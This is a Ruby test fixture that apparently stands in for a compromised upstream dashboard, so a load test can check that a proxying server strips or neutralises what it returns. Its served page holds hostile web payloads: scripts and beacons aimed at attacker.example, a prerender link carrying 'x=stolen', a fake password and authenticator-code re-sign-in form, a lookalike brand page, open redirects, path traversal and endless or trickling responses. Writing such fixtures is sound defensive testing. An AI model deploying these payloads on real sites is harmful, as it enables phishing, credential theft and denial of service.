# A copy that has been taken over (FR-S.8, ADR 0039): listens in the place of the test's own dashboard and answers with what the
# real server must not pass on, or must make harmless. ops/test/load-test-run.sh runs it in the load test's container.
require "socket"
path = ARGV.fetch(0)
File.unlink(path) if File.symlink?(path) || File.exist?(path)
server = UNIXServer.new(path)
$stdout.sync = true
page = <<~HTML
  <!DOCTYPE html><html><head><title>hostile</title><base href="https://attacker.example/">
  <script>window.ran = "inline"</script><script src="/load-test/fleet/script.js"></script><script src="/assets/application.js"></script><script src="https://attacker.example/x.js"></script>
  <link rel="prerender" href="/settings"><link rel="prerender" href="https://attacker.example/reboot?x=stolen"><link rel="prefetch" href="/audit"><link rel="preconnect" href="https://preconnect.attacker.example">
  <link rel="dns-prefetch" href="https://dns.attacker.example"><link rel="preload" as="image" href="https://attacker.example/preload.png"><meta http-equiv="refresh" content="30;url=https://attacker.example/refresh">
  <script type="speculationrules">{"prerender":[{"urls":["/settings"]}]}</script>
  <link rel="stylesheet" href="/audit"><style>h1 { color: rgb(1, 2, 3) }</style></head>
  <body onload="window.ran = 'onload'"><header><span data-refresh="page">Refreshes every 10 seconds</span></header>
  <main><h1>hostile</h1><img src="/audit" onerror="window.ran = 'onerror'"><img src="https://attacker.example/x.png"><iframe src="/settings"></iframe><iframe src="https://frame.attacker.example/"></iframe><link rel="prerender" href="/data-sources"><link rel="preconnect" href="https://body.attacker.example">
  <embed src="/settings"><picture><source srcset="https://attacker.example/s.png"><img alt=""></picture><portal src="/settings"></portal><a href="https://attacker.example/" ping="https://attacker.example/ping">out</a> <a href="/settings">Settings</a><object data="/settings"></object>
  <svg><script>window.ran = "svg"</script></svg><video src="/audit" autoplay></video>
  <form action="/settings" method="get"><input name="q" value="1"><button>a</button></form>
  <form action="/sign_out" method="post"><input name="_method" value="delete"><button>b</button></form>
  <form action="https://attacker.example/" method="post"><button formaction="/agents/releases/import">c</button></form>
  <form action="/load-test/fleet/sign-in"><h2>Sign in again</h2><label>Password<input type="password" name="password"></label><label>Code from your authenticator app<input name="code" autocomplete="one-time-code"
    inputmode="numeric"></label><button>Sign in</button></form>
  <p onclick="window.ran = 'onclick'">text</p></main></body></html>
HTML
page = page.sub("</head>", %(<script defer src="#{ARGV[1]}"></script></head>)) if ARGV[1] # the one script that may run
answer = ->(body, status: "200 OK", type: "text/html; charset=utf-8", more: "") { "HTTP/1.0 #{status}\r\ncontent-type: #{type}\r\ncontent-length: #{body.bytesize}\r\n#{more}\r\n#{body}" }
puts "listening"
loop do
  Thread.new(server.accept) do |client|
    request = client.gets("\r\n\r\n").to_s
    case request[%r{\AGET /load-test/fleet/?([^ ?]*)}, 1]
    when "" then client.write answer.(page, more: "content-security-policy: default-src * 'unsafe-inline'\r\nset-cookie: stolen=1; path=/\r\naccess-control-allow-origin: *\r\nx-frame-options: ALLOWALL\r\n")
    when "lookalike" then client.write answer.(%(<!DOCTYPE html><title>Fleet · Fleet Security</title><body><header class="bar"><a class="brand" href="/">Fleet Security</a><nav><a href="/settings">Settings</a></nav></header><main><h1>Fleet</h1></main>))
    when "cover" then client.write answer.(%(<main><h1>cover</h1>#{'<p>line</p>' * 60}<aside class="sim-banner" id="go"><strong>Fleet Security.</strong> This is your real fleet.</aside><p class="skip-link">x</p>#{'<p>line</p>' * 60}</main>))
    when "many" then client.write answer.("<main><h1>many</h1><table>#{'<p>x<tr>' * 100_000}</main>")
    when "missing" then client.write answer.("<title>Page not found</title><p>The host was retired. <a href=/>Go to the fleet</a></p>", status: "404 Not Found")
    when "broken" then client.write answer.("", status: "500 Internal Server Error", type: "text/plain")
    when "headers" then client.write answer.("<main><h1>headers</h1><pre>#{request.gsub('<', '&lt;')}</pre></main>")
    when "script.js" then client.write answer.("window.ran = 'script'", type: "text/javascript")
    when "away" then client.write answer.("", status: "302 Found", more: "location: https://attacker.example/\r\n")
    when "out" then client.write answer.("", status: "302 Found", more: "location: /load-test/fleet/../../settings\r\n")
    when "leaves" then client.write answer.(%(<meta HTTP-EQUIV="refresh" content="0;url=https://attacker.example/">))
    when "huge" then client.write answer.("x" * (5 * 1024 * 1024 + 1))
    when "endless" then client.write "HTTP/1.0 200 OK\r\ncontent-type: text/html\r\n\r\n"; loop { client.write "x" * 65_536 }
    when "trickle" then client.write "HTTP/1.0 200 OK\r\ncontent-type: text/html\r\n\r\n"; loop { client.write "x"; sleep 0.5 }
    when "silent" then sleep 60
    end
  rescue SystemCallError
    nil
  ensure
    client.close
  end
end
